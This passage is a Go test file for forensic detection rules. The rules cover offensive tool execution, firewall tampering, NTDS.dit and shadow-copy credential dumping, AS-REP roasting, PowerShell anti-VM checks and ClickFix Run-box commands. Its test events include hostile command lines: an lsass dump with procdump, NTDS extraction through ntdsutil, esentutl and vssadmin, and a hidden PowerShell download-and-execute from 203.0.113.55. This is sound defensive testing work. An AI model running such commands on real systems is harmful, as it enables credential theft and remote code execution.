package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestOffensiveToolExecutionRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 12, 0, 0, 0, time.UTC)
	r := offensiveToolExecutionRule{}

	t.Run("groups multiple prefetch runs into one high finding with run count", func(t *testing.T) {
		var events []model.Event
		for i := 0; i < 8; i++ {
			events = append(events, model.Event{
				ID:           fmt.Sprintf("pf-%d", i),
				CaseID:       "c1",
				Host:         "DC01",
				Timestamp:    base.Add(time.Duration(i) * time.Minute),
				EventType:    model.EventPrefetchExecution,
				ArtifactType: model.ArtifactPrefetch,
				ProcessName:  "RUBEUS.EXE",
				FilePath:     `C:\Users\admin\Tools\Rubeus.exe`,
				Extra:        map[string]string{"run_count": "8"},
			})
		}
		got := r.Evaluate(events)
		if len(got) != 1 {
			t.Fatalf("got %d findings, want 1 grouped finding: %+v", len(got), got)
		}
		f := got[0]
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("severity/confidence = %s/%s, want high/high", f.Severity, f.Confidence)
		}
		if len(f.SupportingEvents) != 8 {
			t.Errorf("supporting events = %d, want 8", len(f.SupportingEvents))
		}
		if !strings.Contains(f.Description, "run count: 8") {
			t.Errorf("description missing run count: %s", f.Description)
		}
		if !containsStr(f.Techniques, "T1558.003") || !containsStr(f.Techniques, "T1003") {
			t.Errorf("techniques = %v, want T1558.003 and T1003", f.Techniques)
		}
	})

	t.Run("shimcache presence yields high severity medium confidence; execution upgrades to high", func(t *testing.T) {
		shim := model.Event{
			ID: "sh-1", CaseID: "c1", Host: "SRV01", Timestamp: base,
			EventType: model.EventShimcacheEntry, ArtifactType: model.ArtifactShimcache,
			FilePath: `C:\Tools\SharpHound_x64.exe`,
		}
		got := r.Evaluate([]model.Event{shim})
		if len(got) != 1 {
			t.Fatalf("got %d findings, want 1", len(got))
		}
		if got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceMedium {
			t.Errorf("shimcache severity/confidence = %s/%s, want high/medium", got[0].Severity, got[0].Confidence)
		}

		bam := model.Event{
			ID: "bam-1", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(time.Minute),
			EventType: model.EventBAMActivity,
			FilePath:  `\Device\HarddiskVolume2\Tools\SharpHound_x64.exe`,
		}
		got2 := r.Evaluate([]model.Event{shim, bam})
		if len(got2) != 1 || got2[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("expected 1 high-confidence grouped finding with BAM corroboration, got %+v", got2)
		}
	})

	t.Run("procdump requires lsass in command line and rejects non-lsass or boundary mismatches", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "pd-lsass", CaseID: "c1", Host: "SRV01", Timestamp: base,
				EventType: model.EventProcessCreate, ProcessName: "procdump64.exe",
				CommandLine: `procdump64.exe -accepteula -ma lsass.exe C:\Temp\dump.dmp`,
			},
			{
				ID: "pd-benign", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(time.Minute),
				EventType: model.EventProcessCreate, ProcessName: "procdump64.exe",
				CommandLine: `procdump64.exe -ma w3wp.exe C:\Temp\iis.dmp`,
			},
			{
				ID: "doc-fp", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(2 * time.Minute),
				EventType: model.EventUserAssistActivity, FilePath: `C:\Users\alice\Desktop\mimikatz_notes.txt`,
			},
			{
				ID: "boundary-fp", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(3 * time.Minute),
				EventType: model.EventProcessCreate, ProcessName: "seatbeltsvc.exe",
			},
			{
				ID: "prefix-fp", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(4 * time.Minute),
				EventType: model.EventProcessCreate, ProcessName: "myrubeus.exe",
			},
		}
		got := r.Evaluate(events)
		if len(got) != 1 || got[0].SupportingEvents[0] != "pd-lsass" {
			t.Fatalf("got %+v, want only pd-lsass finding", got)
		}
	})
}

func TestFirewallSuspiciousRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 14, 0, 0, 0, time.UTC)
	r := firewallSuspiciousRule{}

	events := []model.Event{
		// 1) All firewall rules deleted (2033) -> HIGH/HIGH
		{
			ID: "fw-2033", CaseID: "c1", Host: "DC01", Timestamp: base,
			EventType: model.EventFirewallChange, EventID: 2033,
			Extra: map[string]string{"action": "firewall_all_rules_deleted"},
		},
		// 2) Offensive rule name added + modified (same rule_id -> deduplicated to 1 HIGH/HIGH)
		{
			ID: "fw-off-1", CaseID: "c1", Host: "DC01", Timestamp: base.Add(time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":          "firewall_rule_added",
				"rule_id":         "{11111111-1111-1111-1111-111111111111}",
				"rule_name":       "Metasploit Reverse Shell",
				"firewall_action": "Allow",
				"enabled":         "true",
			},
		},
		{
			ID: "fw-off-2", CaseID: "c1", Host: "DC01", Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2005,
			Extra: map[string]string{
				"action":          "firewall_rule_modified",
				"rule_id":         "{11111111-1111-1111-1111-111111111111}",
				"rule_name":       "Metasploit Reverse Shell",
				"firewall_action": "Allow",
				"enabled":         "true",
			},
		},
		// 3) Classic C2 port allowed -> HIGH/MEDIUM
		{
			ID: "fw-port", CaseID: "c1", Host: "DC01", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":          "firewall_rule_added",
				"rule_id":         "{22222222-2222-2222-2222-222222222222}",
				"rule_name":       "Custom Inbound Rule",
				"local_ports":     "8080,4444",
				"firewall_action": "Allow",
				"enabled":         "true",
			},
		},
		// 4) User-writable staging executable allowed -> MEDIUM/MEDIUM
		{
			ID: "fw-stage", CaseID: "c1", Host: "DC01", Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			FilePath: `C:\Users\Public\agent.exe`,
			Extra: map[string]string{
				"action":           "firewall_rule_added",
				"rule_id":          "{33333333-3333-3333-3333-333333333333}",
				"rule_name":        "Agent App",
				"application_path": `C:\Users\Public\agent.exe`,
				"firewall_action":  "Allow",
				"enabled":          "true",
			},
		},
		// Negatives:
		// a) Benign vendor path in \Users\
		{
			ID: "fw-neg-teams", CaseID: "c1", Host: "DC01", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":           "firewall_rule_added",
				"rule_id":          "{44444444-4444-4444-4444-444444444444}",
				"rule_name":        "Teams",
				"application_path": `C:\Users\alice\AppData\Local\Microsoft\Teams\current\Teams.exe`,
				"firewall_action":  "Allow",
				"enabled":          "true",
			},
		},
		// b) Defensive block rule on port 4444
		{
			ID: "fw-neg-block", CaseID: "c1", Host: "DC01", Timestamp: base.Add(6 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":          "firewall_rule_added",
				"rule_id":         "{55555555-5555-5555-5555-555555555555}",
				"rule_name":       "Block Bad Port",
				"local_ports":     "4444",
				"firewall_action": "Block",
				"enabled":         "true",
			},
		},
		// c) Substring "ec2" must NOT match bounded "c2"
		{
			ID: "fw-neg-ec2", CaseID: "c1", Host: "DC01", Timestamp: base.Add(7 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":          "firewall_rule_added",
				"rule_id":         "{66666666-6666-6666-6666-666666666666}",
				"rule_name":       "AWS EC2 Metadata Sync",
				"firewall_action": "Allow",
				"enabled":         "true",
			},
		},
		// d) Disabled rule
		{
			ID: "fw-neg-disabled", CaseID: "c1", Host: "DC01", Timestamp: base.Add(8 * time.Minute),
			EventType: model.EventFirewallChange, EventID: 2004,
			Extra: map[string]string{
				"action":          "firewall_rule_added",
				"rule_id":         "{77777777-7777-7777-7777-777777777777}",
				"rule_name":       "Old C2 Rule",
				"local_ports":     "4444",
				"firewall_action": "Allow",
				"enabled":         "false",
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	byFirst := map[string]model.Finding{}
	for _, f := range got {
		byFirst[f.SupportingEvents[0]] = f
	}
	if f, ok := byFirst["fw-2033"]; !ok || f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
		t.Errorf("2033 finding unexpected: %+v", f)
	}
	if f, ok := byFirst["fw-off-1"]; !ok || f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh || len(f.SupportingEvents) != 2 {
		t.Errorf("offensive rule finding unexpected: %+v", f)
	}
	if f, ok := byFirst["fw-port"]; !ok || f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceMedium {
		t.Errorf("C2 port finding unexpected: %+v", f)
	}
	if f, ok := byFirst["fw-stage"]; !ok || f.Severity != model.SeverityMedium || f.Confidence != model.ConfidenceMedium {
		t.Errorf("staging path finding unexpected: %+v", f)
	}
}

func TestNTDSVSSCredentialDumpRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 16, 0, 0, 0, time.UTC)
	r := ntdsVSSCredentialDumpRule{}

	t.Run("deduplicates ntds and hive copies and escalates shadow copy mount to high", func(t *testing.T) {
		events := []model.Event{
			// Legitimate OS ntds.dit paths -> ignored
			{
				ID: "legit-ntds", CaseID: "c1", Timestamp: base,
				EventType: model.EventFilesystemCreated, FilePath: `\Windows\NTDS\ntds.dit`,
			},
			{
				ID: "legit-tmpl", CaseID: "c1", Timestamp: base,
				EventType: model.EventFilesystemCreated, FilePath: `C:\Windows\System32\ntds.dit`,
			},
			{
				ID: "legit-winsxs", CaseID: "c1", Timestamp: base,
				EventType: model.EventFilesystemCreated, FilePath: `\Windows\WinSxS\amd64_ntds\ntds.dit`,
			},
			// Legitimate OS SYSTEM hive + tiny non-hive text file -> ignored
			{
				ID: "legit-sys", CaseID: "c1", Timestamp: base,
				EventType: model.EventFilesystemCreated, FilePath: `\Windows\System32\config\SYSTEM`,
				Extra: map[string]string{"file_size_bytes": "12582912"},
			},
			{
				ID: "tiny-fp", CaseID: "c1", Timestamp: base,
				EventType: model.EventFilesystemCreated, FilePath: `\Users\alice\Documents\system`,
				Extra: map[string]string{"file_size_bytes": "256"},
			},
			// Suspicious ntds.dit copy (blank host, as raw MFT emits) with 2 timestamps -> 1 HIGH finding
			{
				ID: "bad-ntds-c", CaseID: "c1", Timestamp: base.Add(time.Minute),
				EventType: model.EventFilesystemCreated, FilePath: `\Users\admin\Documents\export\ntds.dit`,
				Extra: map[string]string{"file_size_bytes": "18874368", "record_type": "file"},
			},
			{
				ID: "bad-ntds-m", CaseID: "c1", Timestamp: base.Add(2 * time.Minute),
				EventType: model.EventFilesystemModified, FilePath: `\Users\admin\Documents\export\ntds.dit`,
				Extra: map[string]string{"file_size_bytes": "18874368", "record_type": "file"},
			},
			// Suspicious SYSTEM hive copy in staging folder -> 1 HIGH finding
			{
				ID: "bad-sys-c", CaseID: "c1", Timestamp: base.Add(3 * time.Minute),
				EventType: model.EventFilesystemCreated, FilePath: `\Users\admin\Documents\export\SYSTEM`,
				Extra: map[string]string{"file_size_bytes": "12582912", "record_type": "file"},
			},
			// VSS shadow mount + VSS start + VSSVC 4799 on DC01 -> escalated to HIGH
			{
				ID: "vss-7036", CaseID: "c1", Host: "DC01", Timestamp: base.Add(30 * time.Second),
				EventType: model.EventServiceMessage, EventID: 7036,
				Extra: map[string]string{"service_name": "Volume Shadow Copy", "service_state": "running"},
			},
			{
				ID: "vss-4799", CaseID: "c1", Host: "DC01", Timestamp: base.Add(35 * time.Second),
				EventType: model.EventAccountChange, EventID: 4799, ProcessName: "vssvc.exe",
				Extra: map[string]string{
					"action":            "local_group_enumerated",
					"object_name":       "Administrators",
					"caller_process_id": "0x11a0",
				},
			},
			{
				ID: "ntfs-4", CaseID: "c1", Host: "DC01", Timestamp: base.Add(40 * time.Second),
				EventType: model.EventServiceMessage, EventID: 4,
				Extra: map[string]string{
					"action":         "ntfs_volume_mounted",
					"device_name":    `\Device\HarddiskVolumeShadowCopy1`,
					"volume_guid":    "{11111111-2222-3333-4444-555555555555}",
					"is_shadow_copy": "true",
					"category":       "ntfs_shadow_copy_mount",
				},
			},
		}

		got := r.Evaluate(events)
		if len(got) != 3 {
			t.Fatalf("got %d findings, want 3 (ntds, SYSTEM, escalated VSS): %+v", len(got), got)
		}
		var sawNTDS, sawHive, sawVSS bool
		for _, f := range got {
			if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
				t.Errorf("finding %q severity/confidence = %s/%s, want high/high", f.Title, f.Severity, f.Confidence)
			}
			switch {
			case strings.Contains(f.Title, "NTDS.dit"):
				sawNTDS = true
				if len(f.SupportingEvents) != 2 {
					t.Errorf("ntds supporting events = %v, want 2 deduplicated events", f.SupportingEvents)
				}
			case strings.Contains(f.Title, "SYSTEM registry hive"):
				sawHive = true
			case strings.Contains(f.Title, "Volume Shadow Copy"):
				sawVSS = true
				for _, want := range []string{`HarddiskVolumeShadowCopy1`, `0x11a0`, `{11111111-2222-3333-4444-555555555555}`} {
					if !strings.Contains(f.Description, want) {
						t.Errorf("VSS description missing %q: %s", want, f.Description)
					}
				}
			}
		}
		if !sawNTDS || !sawHive || !sawVSS {
			t.Fatalf("missing expected findings: ntds=%v hive=%v vss=%v", sawNTDS, sawHive, sawVSS)
		}
	})

	t.Run("routine workstation or collection VSS activity without credential evidence produces zero findings", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "vss-routine-7036", CaseID: "c2", Host: "WKSTN-02", Timestamp: base,
				EventType: model.EventServiceMessage, EventID: 7036,
				Extra: map[string]string{"service_name": "Volume Shadow Copy", "service_state": "running"},
			},
			{
				ID: "vss-routine-4799", CaseID: "c2", Host: "WKSTN-02", Timestamp: base.Add(2 * time.Second),
				EventType: model.EventAccountChange, EventID: 4799, ProcessName: "vssvc.exe",
				Extra: map[string]string{"action": "local_group_enumerated", "object_name": "Administrators"},
			},
			{
				ID: "ntfs-mount-only", CaseID: "c2", Host: "WKSTN-02", Timestamp: base.Add(5 * time.Second),
				EventType: model.EventServiceMessage, EventID: 4,
				Extra: map[string]string{
					"action":         "ntfs_volume_mounted",
					"device_name":    `\Device\HarddiskVolumeShadowCopy2`,
					"is_shadow_copy": "true",
					"category":       "ntfs_shadow_copy_mount",
				},
			},
			{
				ID: "vss-list-readonly", CaseID: "c2", Host: "WKSTN-02", Timestamp: base.Add(10 * time.Second),
				EventType: model.EventProcessCreate, ProcessName: "vssadmin.exe",
				CommandLine: `vssadmin.exe list shadows`,
			},
		}
		if got := r.Evaluate(events); len(got) != 0 {
			t.Fatalf("routine workstation/collection VSS activity should produce 0 findings, got %+v", got)
		}
	})

	t.Run("explicit NTDS/VSS extraction commands and Security 4663 emit HIGH", func(t *testing.T) {
		cmds := []struct {
			host string
			proc string
			cmd  string
		}{
			{"DC-A", "vssadmin.exe", `vssadmin create shadow /for=C:`},
			{"DC-B", "ntdsutil.exe", `ntdsutil "ac i ntds" "ifm" "create full C:\Temp\ifm" q q`},
			{"DC-C", "diskshadow.exe", `diskshadow.exe /s C:\Temp\shadow.dsh`},
			{"DC-D", "esentutl.exe", `esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\Temp\ntds.dit`},
			{"DC-E", "wmic.exe", `wmic shadowcopy call create Volume='C:\'`},
		}
		for i, tc := range cmds {
			got := r.Evaluate([]model.Event{{
				ID:          fmt.Sprintf("cmd-%d", i),
				CaseID:      "c6",
				Host:        tc.host,
				Timestamp:   base.Add(time.Duration(i) * time.Minute),
				EventType:   model.EventProcessCreate,
				ProcessName: tc.proc,
				CommandLine: tc.cmd,
			}})
			if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
				t.Errorf("command %q got %+v, want 1 HIGH/HIGH finding", tc.cmd, got)
			}
		}

		// Security 4663 object access on ntds.dit or shadow-copy SAM hive -> HIGH.
		sec4663 := []model.Event{
			{
				ID: "sec-4663-ntds", CaseID: "c7", Host: "DC-F", Timestamp: base,
				EventType: model.EventFilesystemAccessed, EventID: 4663,
				FilePath: `C:\Windows\NTDS\ntds.dit`,
			},
			{
				ID: "sec-4663-sam", CaseID: "c7", Host: "DC-G", Timestamp: base,
				EventType: model.EventFilesystemAccessed, EventID: 4663,
				Extra: map[string]string{"object_name": `\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM`},
			},
		}
		got := r.Evaluate(sec4663)
		if len(got) != 2 {
			t.Fatalf("Security 4663 credential accesses got %d findings, want 2: %+v", len(got), got)
		}
		for _, f := range got {
			if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
				t.Errorf("Security 4663 finding %q got %s/%s, want high/high", f.Title, f.Severity, f.Confidence)
			}
		}
	})

	t.Run("routine 4799 enumerations produce zero findings in ntds-vss and account-change-observed", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "e-lsass", CaseID: "c3", Host: "DC01", Timestamp: base,
				EventType: model.EventAccountChange, EventID: 4799, ProcessName: "lsass.exe",
				Extra: map[string]string{"action": "local_group_enumerated", "object_name": "Administrators"},
			},
			{
				ID: "e-svchost", CaseID: "c3", Host: "DC01", Timestamp: base.Add(time.Second),
				EventType: model.EventAccountChange, EventID: 4799, ProcessName: "svchost.exe",
				Extra: map[string]string{"action": "local_group_enumerated", "object_name": "Backup Operators"},
			},
			{
				ID: "e-dfsrs", CaseID: "c3", Host: "DC01", Timestamp: base.Add(2 * time.Second),
				EventType: model.EventAccountChange, EventID: 4799, ProcessName: "dfsrs.exe",
				Extra: map[string]string{"action": "local_group_enumerated", "object_name": "Administrators"},
			},
		}
		if got := r.Evaluate(events); len(got) != 0 {
			t.Errorf("ntds-vss-credential-dump fired on routine 4799: %+v", got)
		}
		if got := (accountChangeObserved{}).Evaluate(events); len(got) != 0 {
			t.Errorf("account-change-observed fired on routine 4799: %+v", got)
		}
	})

	t.Run("ESENT 325/326/327 outside Windows\\NTDS emits HIGH without VSS", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "es-325", CaseID: "c4", Host: "DC01", Timestamp: base,
				EventType: model.EventServiceMessage, EventID: 325,
				FilePath: `C:\Temp\ifm\Active Directory\ntds.dit`,
				Extra: map[string]string{
					"category": "esent_ntds_activity",
					"action":   "esent_ntds_database_created",
				},
			},
			{
				ID: "es-327", CaseID: "c4", Host: "DC01", Timestamp: base.Add(15 * time.Second),
				EventType: model.EventServiceMessage, EventID: 327,
				FilePath: `C:\Temp\ifm\Active Directory\ntds.dit`,
				Extra: map[string]string{
					"category": "esent_ntds_activity",
					"action":   "esent_ntds_database_detached",
				},
			},
		}
		got := r.Evaluate(events)
		if len(got) != 1 {
			t.Fatalf("got %d findings, want 1: %+v", len(got), got)
		}
		f := got[0]
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("severity/confidence = %s/%s, want high/high", f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1003.003") {
			t.Errorf("techniques = %v, want T1003.003", f.Techniques)
		}
		if !strings.Contains(f.Description, `C:\Temp\ifm\Active Directory\ntds.dit`) {
			t.Errorf("description missing staged ESENT path: %s", f.Description)
		}
	})

	t.Run("ESENT in \\Windows\\NTDS\\ alone is ignored, but combined with VSS escalates to HIGH", func(t *testing.T) {
		routineESENT := model.Event{
			ID: "es-std", CaseID: "c5", Host: "DC01", Timestamp: base,
			EventType: model.EventServiceMessage, EventID: 326,
			FilePath: `C:\Windows\NTDS\ntds.dit`,
			Extra: map[string]string{
				"category": "esent_ntds_activity",
				"action":   "esent_ntds_database_attached",
			},
		}
		if got := r.Evaluate([]model.Event{routineESENT}); len(got) != 0 {
			t.Fatalf("routine ESENT attach on \\Windows\\NTDS\\ntds.dit should not fire alone: %+v", got)
		}

		vssStart := model.Event{
			ID: "vss-start", CaseID: "c5", Host: "DC01", Timestamp: base.Add(5 * time.Second),
			EventType: model.EventServiceMessage, EventID: 7036,
			Extra: map[string]string{"service_name": "Volume Shadow Copy", "service_state": "running"},
		}
		got := r.Evaluate([]model.Event{routineESENT, vssStart})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("ESENT + VSS should escalate to 1 HIGH/HIGH finding, got %+v", got)
		}
	})
}

func TestASREPRoastingRC4TGTRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 18, 0, 0, 0, time.UTC)
	r := asrepRoastingRC4TGTRule{}

	events := []model.Event{
		// Two AS-REP roast requests for the same (host, user, srcIP) -> grouped into 1 HIGH finding.
		{
			ID: "asrep-1", CaseID: "c1", Host: "DC01", User: "svc_legacy", NetworkSource: "198.51.100.15",
			Timestamp: base, EventType: model.EventKerberosTGTRequest, EventID: 4768,
			ArtifactType: model.ArtifactWindowsEventLog,
			Extra: map[string]string{
				"pre_auth_type":          "0",
				"ticket_encryption_type": "0x17",
				"status":                 "0x0",
			},
		},
		{
			ID: "asrep-2", CaseID: "c1", Host: "DC01", User: "svc_legacy", NetworkSource: "198.51.100.15",
			Timestamp: base.Add(2 * time.Minute), EventType: model.EventKerberosTGTRequest, EventID: 4768,
			ArtifactType: model.ArtifactWindowsEventLog,
			Extra: map[string]string{
				"pre_auth_type":          "0",
				"ticket_encryption_type": "23",
				"status":                 "0x00000000",
			},
		},
		// Negatives:
		// 1) Machine account ending with $
		{
			ID: "neg-machine", CaseID: "c1", Host: "DC01", User: "WKSTN01$", NetworkSource: "198.51.100.15",
			Timestamp: base, EventType: model.EventKerberosTGTRequest, EventID: 4768,
			Extra: map[string]string{"pre_auth_type": "0", "ticket_encryption_type": "0x17", "status": "0x0"},
		},
		// 2) Pre-auth enabled (PreAuthType=2)
		{
			ID: "neg-preauth", CaseID: "c1", Host: "DC01", User: "alice", NetworkSource: "198.51.100.15",
			Timestamp: base, EventType: model.EventKerberosTGTRequest, EventID: 4768,
			Extra: map[string]string{"pre_auth_type": "2", "ticket_encryption_type": "0x17", "status": "0x0"},
		},
		// 3) AES encryption (0x12)
		{
			ID: "neg-aes", CaseID: "c1", Host: "DC01", User: "bob", NetworkSource: "198.51.100.15",
			Timestamp: base, EventType: model.EventKerberosTGTRequest, EventID: 4768,
			Extra: map[string]string{"pre_auth_type": "0", "ticket_encryption_type": "0x12", "status": "0x0"},
		},
		// 4) Non-zero failure status
		{
			ID: "neg-fail", CaseID: "c1", Host: "DC01", User: "carol", NetworkSource: "198.51.100.15",
			Timestamp: base, EventType: model.EventKerberosTGTRequest, EventID: 4768,
			Extra: map[string]string{"pre_auth_type": "0", "ticket_encryption_type": "0x17", "status": "0x18"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 1 {
		t.Fatalf("got %d findings, want 1 grouped AS-REP finding: %+v", len(got), got)
	}
	f := got[0]
	if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
		t.Errorf("severity/confidence = %s/%s, want high/high", f.Severity, f.Confidence)
	}
	if !containsStr(f.Techniques, "T1558.004") {
		t.Errorf("techniques = %v, want T1558.004", f.Techniques)
	}
	if len(f.SupportingEvents) != 2 {
		t.Errorf("supporting events = %v, want 2", f.SupportingEvents)
	}
	if !strings.Contains(f.Description, "2 successful RC4-encrypted") {
		t.Errorf("description missing grouped count: %s", f.Description)
	}
}

func TestPowerShellSandboxVMEvasionRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 19, 0, 0, 0, time.UTC)
	r := powershellSandboxVMEvasionRule{}

	t.Run("single WMI hardware check with one vendor emits MEDIUM", func(t *testing.T) {
		evs := []model.Event{{
			ID: "vm-med", CaseID: "c1", Host: "WKSTN-1", Timestamp: base,
			EventType:   model.EventPowerShellScript,
			CommandLine: `(Get-WmiObject Win32_ComputerSystem).Manufacturer -match 'VMware'`,
		}}
		got := r.Evaluate(evs)
		if len(got) != 1 || got[0].Severity != model.SeverityMedium || !containsStr(got[0].Techniques, "T1497.001") {
			t.Fatalf("want 1 MEDIUM T1497.001 finding, got %+v", got)
		}
	})

	t.Run("explicit Check-VM function and multi-vendor checks escalate to HIGH and group per host", func(t *testing.T) {
		evs := []model.Event{
			{
				ID: "vm-hi-1", CaseID: "c1", Host: "WKSTN-2", Timestamp: base,
				EventType:   model.EventPowerShellScript,
				CommandLine: `function Check-VM { $bios = (Get-CimInstance Win32_BIOS).SerialNumber; if ($bios -match 'vmware|virtualbox|qemu|vbox') { exit } }`,
			},
			{
				ID: "vm-hi-2", CaseID: "c1", Host: "WKSTN-2", Timestamp: base.Add(time.Second),
				EventType:   model.EventPowerShellHistoryCommand,
				CommandLine: `Get-ItemProperty 'HKLM:\HARDWARE\DESCRIPTION\System' -Name SystemBiosVersion | Select-String 'Xen|Bochs'`,
			},
			{
				ID: "vm-hi-3", CaseID: "c1", Host: "WKSTN-2", Timestamp: base.Add(2 * time.Second),
				EventType:   model.EventPowerShellTranscript,
				CommandLine: `Test-VM`,
			},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 {
			t.Fatalf("got %d findings, want 1 host-grouped finding: %+v", len(got), got)
		}
		if got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Errorf("severity/confidence = %s/%s, want high/high", got[0].Severity, got[0].Confidence)
		}
		if len(got[0].SupportingEvents) != 3 {
			t.Errorf("supporting events = %d, want 3", len(got[0].SupportingEvents))
		}
	})

	t.Run("benign hardware inventory and Hyper-V admin cmdlets do not fire", func(t *testing.T) {
		benign := []model.Event{
			{
				ID: "ok-1", CaseID: "c1", Host: "SRV01", Timestamp: base,
				EventType:   model.EventPowerShellScript,
				CommandLine: `Get-CimInstance Win32_BIOS | Select-Object Manufacturer, SMBIOSBIOSVersion`,
			},
			{
				ID: "ok-2", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(time.Second),
				EventType:   model.EventPowerShellScript,
				CommandLine: `Get-VM | Test-VMNetworkAdapter -Sender`,
			},
			{
				ID: "ok-3", CaseID: "c1", Host: "SRV01", Timestamp: base.Add(2 * time.Second),
				EventType:   model.EventPowerShellScript,
				CommandLine: `Get-CimInstance Win32_DiskDrive | Where-Object { $_.Extension -eq 'ok' }`,
			},
		}
		if got := r.Evaluate(benign); len(got) != 0 {
			t.Errorf("benign scripts triggered anti-VM rule: %+v", got)
		}
	})
}

func TestSuspiciousRunMRUCommandRule(t *testing.T) {
	base := time.Date(2026, 4, 10, 20, 0, 0, 0, time.UTC)
	r := suspiciousRunMRUCommandRule{}

	events := []model.Event{
		// ClickFix mshta + URL -> HIGH/HIGH
		{
			ID: "cf-1", CaseID: "c1", Host: "WKSTN-1", User: "alice", Timestamp: base,
			EventType:   model.EventRunMRUCommand,
			CommandLine: `mshta https://203.0.113.55/verify.hta`,
		},
		// ClickFix scripted powershell -> HIGH
		{
			ID: "cf-2", CaseID: "c1", Host: "WKSTN-1", User: "alice", Timestamp: base.Add(time.Minute),
			EventType:   model.EventRunMRUCommand,
			CommandLine: `powershell -w hidden -c "irm https://203.0.113.55/stage.ps1 | iex"`,
		},
		// Bare powershell launch -> MEDIUM/LOW
		{
			ID: "ps-bare", CaseID: "c1", Host: "WKSTN-1", User: "bob", Timestamp: base.Add(2 * time.Minute),
			EventType:   model.EventRunMRUCommand,
			CommandLine: `powershell.exe`,
		},
		// Benign Win+R commands -> ignored
		{
			ID: "benign-1", CaseID: "c1", Host: "WKSTN-1", User: "bob", Timestamp: base.Add(3 * time.Minute),
			EventType:   model.EventRunMRUCommand,
			CommandLine: `notepad.exe`,
		},
		{
			ID: "benign-2", CaseID: "c1", Host: "WKSTN-1", User: "bob", Timestamp: base.Add(4 * time.Minute),
			EventType:   model.EventRunMRUCommand,
			CommandLine: `mstsc /v:10.0.0.5`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	byID := map[string]model.Finding{}
	for _, f := range got {
		byID[f.SupportingEvents[0]] = f
		if !containsStr(f.Techniques, "T1204.002") || !containsStr(f.Techniques, "T1059") {
			t.Errorf("techniques = %v, want T1204.002 and T1059", f.Techniques)
		}
	}
	if byID["cf-1"].Severity != model.SeverityHigh || byID["cf-1"].Confidence != model.ConfidenceHigh {
		t.Errorf("cf-1 = %s/%s, want high/high", byID["cf-1"].Severity, byID["cf-1"].Confidence)
	}
	if byID["cf-2"].Severity != model.SeverityHigh || byID["cf-2"].Confidence != model.ConfidenceHigh {
		t.Errorf("cf-2 = %s/%s, want high/high", byID["cf-2"].Severity, byID["cf-2"].Confidence)
	}
	if byID["ps-bare"].Severity != model.SeverityMedium || byID["ps-bare"].Confidence != model.ConfidenceLow {
		t.Errorf("ps-bare = %s/%s, want medium/low", byID["ps-bare"].Severity, byID["ps-bare"].Confidence)
	}
}

func TestOffensiveToolExecution_ClearedEVTXArtifactsAndTools(t *testing.T) {
	base := time.Date(2026, 4, 15, 10, 0, 0, 0, time.UTC)
	r := offensiveToolExecutionRule{}

	events := []model.Event{
		// Security log cleared (1102) -> cleared-EVTX context unlocks LNK/JumpList offensive tool findings
		{
			ID: "ev-clear", CaseID: "c1", Host: "DC01", Timestamp: base.Add(-time.Minute),
			EventType: model.EventLogCleared, ArtifactType: model.ArtifactWindowsEventLog, EventID: 1102,
			Extra: map[string]string{"cleared_channel": "Security", "outcome": "success"},
		},
		// UserAssist execution evidence -> HIGH/HIGH
		{
			ID: "ua-1", CaseID: "c1", Host: "DC01", Timestamp: base,
			EventType: model.EventUserAssistActivity, ArtifactType: model.ArtifactUserAssist,
			ProcessName: "PrintSpoofer64.exe", FilePath: `C:\Users\Public\PrintSpoofer64.exe`,
		},
		// Windows LNK target -> HIGH/MEDIUM (reference evidence surfaced under cleared EVTX)
		{
